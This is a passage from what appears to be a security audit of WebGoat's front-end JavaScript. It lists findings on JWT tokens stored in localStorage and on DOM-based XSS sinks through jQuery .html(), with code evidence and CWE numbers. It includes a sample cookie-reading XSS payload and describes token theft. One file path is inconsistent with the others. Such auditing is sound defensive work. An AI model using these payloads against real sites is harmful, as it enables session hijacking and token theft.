- **Explanation**: Both the access token and, more critically, the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running in the origin. Any XSS vulnerability on the page (or a compromised third-party script) allows an attacker to exfiltrate both tokens with `localStorage.getItem('refresh_token')` and reuse them offline to impersonate the user until the refresh token expires or is revoked — including minting new access tokens. Tokens should be kept in memory and refresh tokens in `HttpOnly`, `Secure`, `SameSite` cookies where possible.

### [LOW] Refresh-token flow sends tokens in both header and body and stores undefined values
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:29-39`
- **CWE**: CWE-1188
- **Evidence**:
```javascript
'Authorization': 'Bearer ' + localStorage.getItem('access_token')
...
data: JSON.stringify({refresh_token: localStorage.getItem('refresh_token')})
...
localStorage.setItem('access_token', apiToken);
localStorage.setItem('refresh_token', refreshToken);
```
- **Explanation**: The `newToken()` call transmits the access token in the `Authorization` header *and* the refresh token in the request body, increasing the exposure surface of both secrets (e.g., body logging, the very access-log leak the code comment at line 19 warns about). Additionally, lines 38–39 assign from the undefined variables `apiToken`/`refreshToken` instead of the AJAX response, so on success `localStorage` is overwritten with `undefined`, destroying the user's valid tokens — an insecure state-handling defect that breaks the token lifecycle rather than an attacker-controlled flaw, hence LOW.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via injection of server-controlled feedback/output with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173` (also `:180`)
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `feedback` and `output` values returned by the assignment endpoints are rendered into the DOM with jQuery `.html()`, which parses and executes embedded HTML/JavaScript. In WebGoat many assignments deliberately echo user-supplied input back in `output` (e.g., the reflected/stored XSS lessons, SQL injection results, etc.). An attacker who can get arbitrary text into the response (e.g., by submitting `<img src=x onerror=alert(document.cookie)>` as an assignment field) achieves script execution in the context of the WebGoat session. Additionally, `removeSlashesFromJSON` (line 168, `str.replace(/\\(.)/g, "$1")`) blindly strips all backslashes, destroying any server-side escaping (e.g., `\x3C` for `<`), so any encoding the server applies to protect these fields is undone before rendering, making the injection reliable even when the server escapes output.

### [HIGH] DOM-based XSS via unescaped error response rendering
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:157`
- **CWE**: CWE-79
- **Evidence**:
```js
onErrorResponse: function (data, b, c) {
    console.error(data);
	if (data.status == 403) {
		this.renderFeedback(data.responseText);
	}
```
- **Explanation**: On a 403 response, the raw `responseText` of the error response is passed to `renderFeedback`, which inserts it into the DOM via `.html()`. If any endpoint (or an injected/proxied response) returns attacker-controlled HTML in a 403 body, that markup — including script — is executed in the user's session. Combined with the `.html()` sink in `renderFeedback`, this turns any server error page containing reflected input into an XSS vector.

### [MEDIUM] DOM-based XSS in test helper using `.html()` with unvalidated parameter
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```js
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: `showTestParam` writes its `param` argument directly into the lesson content area using `.html()`. Any caller (e.g., debug code, URL/route-driven code, or another lesson script) that passes user-controlled data to this function results in arbitrary HTML/JavaScript injection into the page. Even though it is labeled "for testing", it is a live `.html()` sink reachable in the shipped view and should use `.text()`.

### [LOW] Arbitrary function dispatch driven by attacker-influenceable DOM attributes
- **File**: `src/main/resources/application/static/js/goatApp/view/LessonContentView.js:86-95` (lines 86–95, 123–129)
- **CWE**: CWE-79
- **Evidence**:
```js
var prepareDataFunctionName = $(curForm).attr('prepareData');
var callbackFunctionName = $(curForm).attr('callback');
var submitData = (typeof webgoat.customjs[prepareDataFunctionName] === 'function') ? webgoat.customjs[prepareDataFunctionName]() : $(curForm).serialize();
...
var successCallbackFunction = (typeof webgoat.customjs[successCallBackFunctionName] === 'function') ? webgoat.customjs[successCallBackFunctionName] : function () {};
```
- **Explanation**: Callback function names are read from arbitrary form attributes (`prepareData`, `callback`, `successCallback`, `failureCallback`, `additionalHeaders`) and resolved against the global `webgoat.customjs` object. If an attacker can inject or alter lesson HTML (e.g., via a stored-XSS foothold in lesson content or a compromised/mitm'd lesson page), they control which global functions execute at submission time and can invoke any function exposed on `webgoat.customjs` with no arguments, chaining it into full script execution. This is a hardening weakness that amplifies any content-injection issue rather than being directly exploitable on its own.
